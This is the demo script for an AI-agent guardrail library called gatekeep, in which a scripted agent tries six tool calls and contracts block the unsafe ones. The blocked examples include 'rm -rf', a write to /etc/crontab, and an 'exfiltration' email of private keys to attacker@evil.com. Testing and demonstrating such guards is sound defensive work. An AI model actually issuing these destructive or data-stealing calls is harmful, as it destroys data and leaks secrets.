"""
gatekeep — end-to-end demo

A scripted "agent loop" attempts a series of tool calls, some of which
violate contracts.  Watch the contracts stop bad calls in real time.

Run:
    python examples/demo.py

No real LLM required — the agent is scripted for repeatability.
"""
import os
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from gatekeep import configure_logger
from gatekeep.core import ContractViolationError
from gatekeep.storage import LocalFileBackend

# Point the event log at a demo-local file so we don't pollute ~/.gatekeep
DEMO_LOG = "/tmp/gatekeep_demo/events.jsonl"
os.makedirs(os.path.dirname(DEMO_LOG), exist_ok=True)
# Fresh log each demo run
open(DEMO_LOG, "w").close()
configure_logger(log_path=DEMO_LOG)

# Import the pre-built toy MCP server (loads contracts into registry as a side effect)
from examples.mcp_server import build_middleware

RESET  = "\033[0m"
BOLD   = "\033[1m"
GREEN  = "\033[32m"
RED    = "\033[31m"
YELLOW = "\033[33m"
CYAN   = "\033[36m"
DIM    = "\033[2m"


def banner(text: str) -> None:
    width = 72
    print(flush=True)
    print(BOLD + CYAN + "─" * width + RESET, flush=True)
    print(BOLD + CYAN + f"  {text}" + RESET, flush=True)
    print(BOLD + CYAN + "─" * width + RESET, flush=True)


def agent_says(text: str) -> None:
    print(f"\n{BOLD}[AGENT]{RESET}  {text}", flush=True)


def result_ok(text: str) -> None:
    print(f"{GREEN}[OK]{RESET}     {text}", flush=True)


def result_blocked(e: ContractViolationError) -> None:
    print(f"{RED}[BLOCKED]{RESET} call was stopped by the contract layer", flush=True)


def pause(seconds: float = 0.6) -> None:
    sys.stdout.flush()
    sys.stderr.flush()
    time.sleep(seconds)


def run_demo():
    mw = build_middleware()

    banner("gatekeep  —  runtime contract demo")
    print(f"""
{DIM}Contracts are enforced on every tool call before execution.
Blocked calls print the rule that failed and the decision.
Event log → {DEMO_LOG}{RESET}
""", flush=True)
    pause()

    # ── 1. Safe shell command ────────────────────────────────────────────────
    banner("Scenario 1: safe shell command  (should PASS)")
    agent_says('call shell_execute(command="ls /tmp")')
    pause()
    try:
        out = mw.dispatch("shell_execute", {"command": "ls /tmp"})
        result_ok(out)
    except ContractViolationError as e:
        result_blocked(e)
    pause()

    # ── 2. Dangerous shell command ───────────────────────────────────────────
    banner('Scenario 2: dangerous command — "rm" is on the denylist  (should BLOCK)')
    agent_says('call shell_execute(command="rm -rf /important")')
    pause()
    try:
        out = mw.dispatch("shell_execute", {"command": "rm -rf /important"})
        result_ok(out)
    except ContractViolationError as e:
        result_blocked(e)
    pause()

    # ── 3. File write inside sandbox ─────────────────────────────────────────
    banner("Scenario 3: write file inside sandbox  (should PASS)")
    safe_path = "/tmp/gatekeep_sandbox/notes.txt"
    agent_says(f'call write_file(path="{safe_path}", content="hello")')
    pause()
    try:
        out = mw.dispatch("write_file", {"path": safe_path, "content": "hello from the agent\n"})
        result_ok(out)
    except ContractViolationError as e:
        result_blocked(e)
    pause()

    # ── 4. File write outside sandbox ────────────────────────────────────────
    banner("Scenario 4: write file outside sandbox  (should BLOCK)")
    agent_says('call write_file(path="/etc/crontab", content="evil payload")')
    pause()
    try:
        out = mw.dispatch("write_file", {"path": "/etc/crontab", "content": "evil payload"})
        result_ok(out)
    except ContractViolationError as e:
        result_blocked(e)
    pause()

    # ── 5. Email to wrong domain — hard block ────────────────────────────────
    banner("Scenario 5: email to external address  (should BLOCK — wrong domain)")
    agent_says('call send_email_domain_check(to="attacker@evil.com", ...)')
    pause()
    try:
        out = mw.dispatch("send_email_domain_check", {
            "to": "attacker@evil.com",
            "subject": "Exfiltration attempt",
            "body": "Here are the private keys…",
        })
        result_ok(out)
    except ContractViolationError as e:
        result_blocked(e)
    pause()

    # ── 6. Email to correct domain — needs human approval ───────────────────
    banner("Scenario 6: email to @company.com  (ask-human policy — you decide)")
    agent_says('call send_email(to="alice@company.com", subject="report", body="...")')
    print(f"\n{YELLOW}  (The contract will pause and ask you to approve or deny.){RESET}\n", flush=True)
    pause()
    try:
        out = mw.dispatch("send_email", {
            "to": "alice@company.com",
            "subject": "Weekly report",
            "body": "Please find the weekly summary attached.",
        })
        result_ok(out)
    except ContractViolationError as e:
        result_blocked(e)
    pause()

    # ── Summary ───────────────────────────────────────────────────────────────
    from gatekeep import get_event_logger
    events = get_event_logger().read_events()
    banner("Demo complete — event log summary")
    print(f"\n  {len(events)} events recorded to {DEMO_LOG}\n", flush=True)

    counts: dict = {}
    for ev in events:
        counts[ev["event"]] = counts.get(ev["event"], 0) + 1

    for etype, n in sorted(counts.items()):
        color = GREEN if etype == "allowed" else (RED if etype in ("blocked", "denied") else YELLOW)
        print(f"  {color}{etype:<12}{RESET} {n}", flush=True)

    print()


if __name__ == "__main__":
    run_demo()
